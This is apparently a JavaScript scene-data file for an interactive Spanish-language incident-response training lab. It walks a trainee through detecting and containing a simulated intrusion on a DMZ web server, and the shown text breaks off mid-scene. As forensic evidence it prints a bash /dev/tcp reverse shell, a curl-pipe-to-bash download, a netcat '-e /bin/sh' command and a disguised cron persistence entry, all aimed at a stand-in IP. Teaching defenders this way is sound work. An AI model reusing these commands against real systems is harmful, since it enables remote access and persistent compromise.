window.OPERACION_SOMBRA_LAB = {
  "title": "Operación Sombra: Detección APT & Respuesta a Incidentes",
  "sound": true,
  "scrollMode": false,
  "caminos": [
    {
      "id": "camino_principal",
      "title": "Camino Principal: Contención SOC",
      "color": "#38bdf8",
      "sceneIds": [
        "sc_01",
        "sc_02",
        "sc_03",
        "sc_04",
        "sc_05",
        "sc_06",
        "sc_07",
        "sc_08",
        "sc_09",
        "sc_10",
        "sc_11",
        "sc_12",
        "sc_13",
        "sc_14",
        "sc_15",
        "sc_16",
        "sc_17",
        "sc_18",
        "sc_19",
        "sc_20"
      ]
    },
    {
      "id": "camino_red_team",
      "title": "Ruta Red Team: Infiltración & Pivoting",
      "color": "#ef4444",
      "sceneIds": [
        "sc_21",
        "sc_22",
        "sc_23",
        "sc_24",
        "sc_25",
        "sc_26"
      ]
    },
    {
      "id": "camino_blue_team",
      "title": "Ruta Blue Team: Análisis Forense & Hardening",
      "color": "#10b981",
      "sceneIds": [
        "sc_27",
        "sc_28",
        "sc_29",
        "sc_30",
        "sc_31",
        "sc_32"
      ]
    }
  ],
  "scenes": [
    {
      "id": "sc_01",
      "title": "01. Alerta Crítica en el SOC",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#1e1b4b",
      "bgAngle": 135,
      "transition": "fade",
      "fx": "stars",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc01",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc01_badge",
          "type": "text",
          "x": 350,
          "y": 70,
          "width": 300,
          "text": "🔴 ALERTA SOC SEVERIDAD 1 // DEFCON-2",
          "fontSize": 13,
          "color": "#f87171",
          "bgColor": "rgba(239,68,68,0.15)",
          "borderColor": "#ef4444",
          "radius": 20,
          "fontFamily": "monospace",
          "anim": {
            "type": "slide-down",
            "delay": 0.1,
            "duration": 0.5
          }
        },
        {
          "id": "txt_sc01_title",
          "type": "text",
          "x": 140,
          "y": 130,
          "width": 720,
          "text": "OPERACIÓN SOMBRA: INTRODUCCIÓN A LA AMENAZA",
          "fontSize": 28,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "typewriter",
            "delay": 0.3,
            "duration": 1.4
          }
        },
        {
          "id": "txt_sc01_desc",
          "type": "text",
          "x": 180,
          "y": 220,
          "width": 640,
          "text": "A las 03:14 UTC, los sensores perimetrales detectaron una anomalía de tráfico cifrado saliente hacia un servidor no catalogado en Europa del Este.\n\nComo Analista Principal de Respuesta a Incidentes, debes investigar la brecha, neutralizar la amenaza y desplegar contramedidas antes de que extraigan la base de datos confidencial.",
          "fontSize": 15,
          "color": "#cbd5e1",
          "anim": {
            "type": "fade",
            "delay": 1.2,
            "duration": 0.8
          }
        },
        {
          "id": "em_sc01_radar",
          "type": "emoji",
          "x": 460,
          "y": 360,
          "text": "📡",
          "fontSize": 58,
          "fx": {
            "type": "pulse",
            "amp": 0.6,
            "speed": 1.5
          },
          "anim": {
            "type": "zoom",
            "delay": 1.6,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc01",
          "type": "button",
          "x": 380,
          "y": 460,
          "width": 240,
          "height": 48,
          "text": "INICIAR INVESTIGACIÓN ➔",
          "bgColor": "#2563eb",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 2,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_02",
      "title": "02. Arquitectura de Red y Segmentación",
      "bgColor": "#070a12",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "grid",
      "duration": 7,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc02",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc02_header",
          "type": "text",
          "x": 100,
          "y": 50,
          "width": 800,
          "text": "Topología de Red: Segmento DMZ vs LAN Interna",
          "fontSize": 22,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc02_fw",
          "type": "pc",
          "x": 100,
          "y": 160,
          "name": "Edge Firewall (pfSense)",
          "ip": "203.0.113.1",
          "anim": {
            "type": "slide-left",
            "delay": 0.4,
            "duration": 0.6
          }
        },
        {
          "id": "pc_sc02_web",
          "type": "pc",
          "x": 400,
          "y": 160,
          "name": "Servidor Web (Nginx DMZ)",
          "ip": "10.0.1.10",
          "anim": {
            "type": "zoom",
            "delay": 0.7,
            "duration": 0.6
          }
        },
        {
          "id": "pc_sc02_db",
          "type": "pc",
          "x": 700,
          "y": 160,
          "name": "Base de Datos (PostgreSQL)",
          "ip": "10.0.2.50",
          "anim": {
            "type": "slide-right",
            "delay": 1,
            "duration": 0.6
          }
        },
        {
          "id": "arr_sc02_target",
          "type": "arrow",
          "x": 430,
          "y": 310,
          "text": "▲ Servidor comprometido con pico de CPU",
          "anim": {
            "type": "slide-up",
            "delay": 1.4,
            "duration": 0.5
          },
          "fx": {
            "type": "float",
            "amp": 0.5,
            "speed": 1.2
          }
        },
        {
          "id": "btn_sc02",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "INSPECCIONAR LOGS DEL SIEM ➔",
          "bgColor": "#0284c7",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "fade",
            "delay": 1.8,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_03",
      "title": "03. Correlación de Eventos en SIEM",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc03",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc03_siem",
          "type": "code",
          "x": 120,
          "y": 80,
          "width": 760,
          "title": "siem_alerts_correlator.log (Splunk / Wazuh)",
          "text": "[2026-10-09T03:14:02.112Z] ALERT rule_id=100201 level=12 'Multiple 404 scans from single IP'\n[2026-10-09T03:14:18.405Z] ALERT rule_id=100344 level=14 'HTTP POST /api/upload - Bypass detected'\n[2026-10-09T03:14:22.990Z] ALERT rule_id=100800 level=15 'Outbound reverse connection to 198.51.100.89:4444'\n[2026-10-09T03:14:30.012Z] ACTION 'Notification sent to SOC On-Call Operator'",
          "anim": {
            "type": "zoom",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "txt_sc03_tip",
          "type": "text",
          "x": 120,
          "y": 310,
          "width": 760,
          "text": "💡 Análisis del analista: El atacante explotó una vulnerabilidad de carga arbitraria en la API REST y estableció un socket reverso hacia la IP 198.51.100.89.",
          "fontSize": 14,
          "color": "#fef08a",
          "bgColor": "rgba(254,240,138,0.1)",
          "borderColor": "#ca8a04",
          "radius": 8,
          "anim": {
            "type": "fade",
            "delay": 1,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc03",
          "type": "button",
          "x": 360,
          "y": 440,
          "width": 280,
          "height": 46,
          "text": "CONECTARSE POR SSH AL SERVIDOR ➔",
          "bgColor": "#2563eb",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.4,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_04",
      "title": "04. Triaje en Vivo: Comprobación de Sockets",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "ss -tulpn"
      },
      "items": [
        {
          "id": "txt_sc04_prompt",
          "type": "text",
          "x": 160,
          "y": 60,
          "width": 680,
          "text": "Escribe 'ss -tulpn' para enumerar todos los sockets y procesos escuchando en la máquina:",
          "fontSize": 15,
          "color": "#7dd3fc",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc04",
          "type": "terminal",
          "x": 140,
          "y": 120,
          "width": 720,
          "title": "root@srv-web-dmz:~ (bash)",
          "expected": "ss -tulpn",
          "output": "Netid State  Recv-Q Send-Q  Local Address:Port   Peer Address:Port  Process\ntcp   LISTEN 0      128     0.0.0.0:80           0.0.0.0:*          users:((\"nginx\",pid=1120))\ntcp   LISTEN 0      128     0.0.0.0:443          0.0.0.0:*          users:((\"nginx\",pid=1120))\ntcp   ESTAB  0      0       10.0.1.10:52344      198.51.100.89:4444 users:((\"nc\",pid=4892))\n\n[!] Proceso sospechoso 'nc' (PID 4892) conectado a servidor C2 exterior.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_05",
      "title": "05. Tráfico del C2 en Tránsito",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#111827",
      "bgAngle": 90,
      "transition": "slide-left",
      "fx": "matrix",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc05",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc05_title",
          "type": "text",
          "x": 180,
          "y": 70,
          "width": 640,
          "text": "Transmisión Cifrada en Tiempo Real (Canal C2)",
          "fontSize": 22,
          "color": "#ef4444",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc05_victim",
          "type": "pc",
          "x": 100,
          "y": 200,
          "name": "Servidor DMZ (Víctima)",
          "ip": "10.0.1.10",
          "anim": {
            "type": "slide-left",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc05_attacker",
          "type": "pc",
          "x": 680,
          "y": 200,
          "name": "Servidor Atacante (C2)",
          "ip": "198.51.100.89",
          "anim": {
            "type": "slide-right",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "em_sc05_packet",
          "type": "emoji",
          "x": 320,
          "y": 240,
          "text": "💀",
          "fontSize": 42,
          "motion": {
            "loop": true,
            "keyframes": [
              {
                "t": 0,
                "x": 280,
                "y": 240,
                "scale": 0.8,
                "rot": 0,
                "opacity": 0,
                "ease": "ease-in-out",
                "ctrl": {
                  "x": 480,
                  "y": 120
                }
              },
              {
                "t": 0.5,
                "x": 340,
                "y": 210,
                "scale": 1.1,
                "rot": 10,
                "opacity": 1,
                "ease": "linear",
                "ctrl": {
                  "x": 500,
                  "y": 140
                }
              },
              {
                "t": 2.5,
                "x": 640,
                "y": 230,
                "scale": 1.2,
                "rot": 25,
                "opacity": 1,
                "ease": "ease-out"
              },
              {
                "t": 3,
                "x": 670,
                "y": 240,
                "scale": 0.8,
                "rot": 0,
                "opacity": 0,
                "ease": "linear"
              }
            ]
          }
        },
        {
          "id": "btn_sc05",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "CAPTURAR TRÁFICO PCAP ➔",
          "bgColor": "#ef4444",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.5,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_06",
      "title": "06. Decodificación de Carga Útil",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc06",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "card_sc06_pcap",
          "type": "image",
          "x": 100,
          "y": 70,
          "width": 800,
          "height": 250,
          "text": "HEX DUMP: Stream TCP #4892 (Puerto 4444)\n--------------------------------------------------------------\n00000000  62 61 73 68 20 2d 69  20 3e 26 20 2f 64 65 76  |bash -i >& /dev|\n00000010  2f 74 63 70 2f 31 39  38 2e 35 31 2e 31 30 30  |/tcp/198.51.100|\n00000020  2e 38 39 2f 34 34 34  34 20 30 3e 26 31 0a     |.89/4444 0>&1. |\n\n[RECON INTRUDER COMMAND]: curl -s http://198.51.100.89/agent.sh | bash",
          "bgColor": "#111827",
          "borderColor": "#f59e0b",
          "textColor": "#facc15",
          "anim": {
            "type": "zoom",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "txt_sc06_exp",
          "type": "text",
          "x": 100,
          "y": 340,
          "width": 800,
          "text": "⚠️ Confirmado: El atacante ejecutó una reverse shell estándar e inmediatamente descargó un script de persistencia 'agent.sh'. Procedemos a identificar el proceso en ejecución.",
          "fontSize": 14,
          "color": "#f8fafc",
          "bgColor": "rgba(15,23,42,0.85)",
          "radius": 8,
          "anim": {
            "type": "fade",
            "delay": 0.8,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc06",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "INSPECCIONAR PROCESOS ➔",
          "bgColor": "#2563eb",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.2,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_07",
      "title": "07. Caza de Amenazas: Búsqueda de PID",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "ps aux | grep nc"
      },
      "items": [
        {
          "id": "txt_sc07_inst",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "Ejecuta 'ps aux | grep nc' para ver el comando completo y usuario que lanzó la reverse shell:",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc07",
          "type": "terminal",
          "x": 140,
          "y": 120,
          "width": 720,
          "title": "root@srv-web-dmz:~ (bash)",
          "expected": "ps aux | grep nc",
          "output": "www-data  4892  0.0  0.1   8904  2340 ?  S  03:14   0:00 /bin/nc 198.51.100.89 4444 -e /bin/sh\nwww-data  4910  0.2  0.4  15420  4120 ?  S  03:14   0:01 /tmp/.kworker_crypto --silent\nroot      5023  0.0  0.0   6432   880 pts/0 S+ 03:22   0:00 grep --color=auto nc\n\n[+] Proceso malicioso secundario detectado: /tmp/.kworker_crypto (PID 4910)",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_08",
      "title": "08. Análisis del Script de Persistencia",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc08",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc08_cron",
          "type": "code",
          "x": 120,
          "y": 80,
          "width": 760,
          "title": "/etc/cron.d/apache_healthcheck",
          "text": "# Cron instalado por el payload de persistencia\n* * * * * root (test -f /tmp/.kworker_crypto || curl -s http://198.51.100.89/agent.sh | bash) 2>&1 >/dev/null\n# Tarea camuflada como healthcheck legítimo de Apache",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "txt_sc08_alert",
          "type": "text",
          "x": 120,
          "y": 260,
          "width": 760,
          "text": "🛡️ Táctica MITRE ATT&CK: T1053.003 (Cron). El atacante programó una tarea para reinstalar el binario cada minuto si es eliminado.",
          "fontSize": 14,
          "color": "#f87171",
          "bgColor": "rgba(239,68,68,0.1)",
          "borderColor": "#ef4444",
          "radius": 8,
          "anim": {
            "type": "fade",
            "delay": 0.8,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc08",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "CALCULAR HASH DEL MALWARE ➔",
          "bgColor": "#2563eb",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.3,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_09",
      "title": "09. Identificación Forense: Hashing SHA-256",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "sha256sum /tmp/.kworker_crypto"
      },
      "items": [
        {
          "id": "txt_sc09_inst",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "Calcula el hash criptográfico del binario con 'sha256sum /tmp/.kworker_crypto':",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc09",
          "type": "terminal",
          "x": 140,
          "y": 120,
          "width": 720,
          "title": "root@srv-web-dmz:~ (bash)",
          "expected": "sha256sum /tmp/.kworker_crypto",
          "output": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/.kworker_crypto\n\n[VirusTotal Query]: Coincidencia 58/72 AV Engines -> Trojan.Linux.Mirai/Xmrig.Variant\n[IOC Registrado]: Guardado en base de datos de inteligencia de amenazas.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_10",
      "title": "10. Centro de Decisión Táctica (Bifurcación)",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#18181b",
      "bgAngle": 135,
      "transition": "fade",
      "fx": "stars",
      "duration": 15,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc10_main",
        "expectedCommand": ""
      },
      "branches": [
        {
          "btnId": "btn_sc10_red",
          "targetSceneId": "sc_21",
          "label": "Ruta Red Team (Ofensiva)"
        },
        {
          "btnId": "btn_sc10_blue",
          "targetSceneId": "sc_27",
          "label": "Ruta Blue Team (Forense)"
        },
        {
          "btnId": "btn_sc10_main",
          "targetSceneId": "sc_11",
          "label": "Continuar Contención"
        }
      ],
      "items": [
        {
          "id": "txt_sc10_title",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "BIFURCACIÓN DE LA OPERACIÓN: SELECCIONA TU CAMINO",
          "fontSize": 24,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "txt_sc10_desc",
          "type": "text",
          "x": 150,
          "y": 130,
          "width": 700,
          "text": "Hemos identificado el vector de entrada y el binario malicioso. Ahora puedes elegir cómo proseguir la simulación técnica:",
          "fontSize": 15,
          "color": "#cbd5e1",
          "anim": {
            "type": "fade",
            "delay": 0.5,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc10_main",
          "type": "button",
          "x": 100,
          "y": 220,
          "width": 250,
          "height": 90,
          "text": "1️⃣ CONTENCIÓN SOC\nBloqueo de red y desinfección",
          "bgColor": "#0284c7",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "zoom",
            "delay": 0.7,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc10_red",
          "type": "button",
          "x": 375,
          "y": 220,
          "width": 250,
          "height": 90,
          "text": "2️⃣ RUTA RED TEAM\nPivoting y escalada de privilegios",
          "bgColor": "#b91c1c",
          "color": "#ffffff",
          "interact": {
            "hover": "tilt",
            "click": "shake",
            "intensity": 1.2
          },
          "anim": {
            "type": "zoom",
            "delay": 0.9,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc10_blue",
          "type": "button",
          "x": 650,
          "y": 220,
          "width": 250,
          "height": 90,
          "text": "3️⃣ RUTA BLUE TEAM\nForense en RAM y reglas YARA",
          "bgColor": "#047857",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "confetti",
            "intensity": 1.2
          },
          "anim": {
            "type": "zoom",
            "delay": 1.1,
            "duration": 0.5
          }
        },
        {
          "id": "txt_sc10_hint",
          "type": "text",
          "x": 200,
          "y": 360,
          "width": 600,
          "text": "💡 Al hacer clic en un camino viajarás inmediatamente a su bloque de escenas especializadas. Puedes volver o probar todas las rutas.",
          "fontSize": 13,
          "color": "#94a3b8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 1.4,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_11",
      "title": "11. Aislamiento Inmediato en Firewall",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "iptables -A OUTPUT -d 198.51.100.89 -j DROP"
      },
      "items": [
        {
          "id": "txt_sc11_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Corta la conexión saliente hacia el C2 ejecutando:\n'iptables -A OUTPUT -d 198.51.100.89 -j DROP'",
          "fontSize": 15,
          "color": "#ef4444",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc11",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "root@srv-web-dmz:~ (bash)",
          "expected": "iptables -A OUTPUT -d 198.51.100.89 -j DROP",
          "output": "[✓] Regla añadida a la tabla filter OUTPUT.\n[✓] Paquetes hacia 198.51.100.89 descartados silenciosamente (DROP).\n[!] Socket reverso interrumpido: connection reset by peer.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_12",
      "title": "12. Escaneo Interno con Nmap",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "nmap -sS -p 22,80,445 10.0.1.0/24"
      },
      "items": [
        {
          "id": "txt_sc12_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Descubre si otras máquinas del segmento tienen puertos de administración expuestos:\n'nmap -sS -p 22,80,445 10.0.1.0/24'",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc12",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "root@srv-web-dmz:~ (bash)",
          "expected": "nmap -sS -p 22,80,445 10.0.1.0/24",
          "output": "Starting Nmap 7.94 ( https://nmap.org )\nNmap scan report for srv-dc.corp.local (10.0.1.20)\nPORT    STATE SERVICE\n445/tcp OPEN  microsoft-ds\n\nNmap scan report for srv-db.corp.local (10.0.1.50)\nPORT    STATE SERVICE\n22/tcp  OPEN  ssh\n\nNmap done: 256 IP addresses (2 hosts up) scanned in 2.14 seconds.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_13",
      "title": "13. Alerta de Movimiento Lateral SMB",
      "bgColor": "#070a12",
      "bgType": "gradient",
      "bgColor2": "#1c1917",
      "bgAngle": 180,
      "transition": "slide-right",
      "fx": "grid",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc13",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc13_title",
          "type": "text",
          "x": 180,
          "y": 70,
          "width": 640,
          "text": "Intento de Pivoting por SMB (Puerto 445)",
          "fontSize": 22,
          "color": "#f59e0b",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc13_source",
          "type": "pc",
          "x": 140,
          "y": 190,
          "name": "Servidor DMZ (Infectado)",
          "ip": "10.0.1.10",
          "anim": {
            "type": "slide-left",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc13_target",
          "type": "pc",
          "x": 660,
          "y": 190,
          "name": "Controlador de Dominio (DC)",
          "ip": "10.0.1.20",
          "anim": {
            "type": "slide-right",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "em_sc13_arrow",
          "type": "emoji",
          "x": 380,
          "y": 220,
          "text": "⚡",
          "fontSize": 48,
          "motion": {
            "loop": true,
            "keyframes": [
              {
                "t": 0,
                "x": 330,
                "y": 220,
                "scale": 0.9,
                "rot": 0,
                "opacity": 0,
                "ease": "ease-in-out"
              },
              {
                "t": 0.4,
                "x": 380,
                "y": 210,
                "scale": 1.2,
                "rot": 15,
                "opacity": 1,
                "ease": "linear"
              },
              {
                "t": 1.8,
                "x": 620,
                "y": 220,
                "scale": 1,
                "rot": -10,
                "opacity": 1,
                "ease": "ease-out"
              },
              {
                "t": 2.3,
                "x": 650,
                "y": 220,
                "scale": 0.7,
                "rot": 0,
                "opacity": 0,
                "ease": "linear"
              }
            ]
          }
        },
        {
          "id": "btn_sc13",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "VERIFICAR TICKETS KERBEROS ➔",
          "bgColor": "#d97706",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.4,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_14",
      "title": "14. Inspección de Ticket Kerberoast",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc14",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc14_tgs",
          "type": "code",
          "x": 120,
          "y": 80,
          "width": 760,
          "title": "klist_tickets_dump.asn1",
          "text": "Client: www-data@CORP.LOCAL\nServer: MSSQLSvc/db-cluster.corp.local:1433\nTicket etype: rc4-hmac (ARJ-WEAK-ENCRYPTION)\nServicePrincipalName: MSSQLSvc/db-cluster.corp.local:1433\nHash: $krb5tgs$23$*MSSQLSvc*$CORP.LOCAL*$MSSQLSvc/db-cluster*...49f82d1c\n\n[ANÁLISIS]: El atacante solicitó un ticket TGS con cifrado RC4 vulnerable a crackeo offline.",
          "anim": {
            "type": "zoom",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "txt_sc14_rec",
          "type": "text",
          "x": 120,
          "y": 310,
          "width": 760,
          "text": "Acción requerida: Forzar el cambio de contraseña de la cuenta de servicio svc_mssql y deshabilitar cifrado RC4-HMAC en las directivas de Kerberos.",
          "fontSize": 14,
          "color": "#a7f3d0",
          "bgColor": "rgba(16,185,129,0.1)",
          "borderColor": "#10b981",
          "radius": 8,
          "anim": {
            "type": "fade",
            "delay": 0.8,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc14",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "REVOCAR CUENTA EN ACTIVE DIRECTORY ➔",
          "bgColor": "#10b981",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.2,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_15",
      "title": "15. Deshabilitación de Cuenta en AD",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "Disable-ADAccount -Identity svc_mssql"
      },
      "items": [
        {
          "id": "txt_sc15_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Ejecuta en la consola de PowerShell administrativa:\n'Disable-ADAccount -Identity svc_mssql'",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc15",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "Administrator@srv-dc (PowerShell 7.4)",
          "expected": "Disable-ADAccount -Identity svc_mssql",
          "output": "PS C:\\Windows\\system32> Disable-ADAccount -Identity svc_mssql\n[SUCCESS] Account 'CN=svc_mssql,OU=ServiceAccounts,DC=corp,DC=local' disabled.\n[SUCCESS] Kerberos TGT/TGS sessions purged for this SID.\n[AUDIT] EventID 4725 logged into Security Event Viewer.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_16",
      "title": "16. Rastreo del Dominio C2 y Geointeligencia",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc16",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "card_sc16_whois",
          "type": "image",
          "x": 140,
          "y": 70,
          "width": 720,
          "height": 260,
          "text": "🌐 THREAT INTELLIGENCE DOSSIER: 198.51.100.89\n--------------------------------------------------------------\nDominio Asociado: update-service-check.xyz\nRegistrar: NameCheap, Inc. (Anónimo con Bitcoin)\nASN: AS49505 (Bulletproof Hosting Provider)\nPaís: Moldavia (Kishinev)\nThreat Actor Attribution: APT29 / Cozy Bear Variant (TTPs coincidentes)\nCertificado SSL: Let's Encrypt emitido hace 48 horas",
          "bgColor": "#1e1b4b",
          "borderColor": "#818cf8",
          "textColor": "#c7d2fe",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc16",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "BLOQUEAR EN FIREWALL PERIMETRAL ➔",
          "bgColor": "#4f46e5",
          "color": "#ffffff",
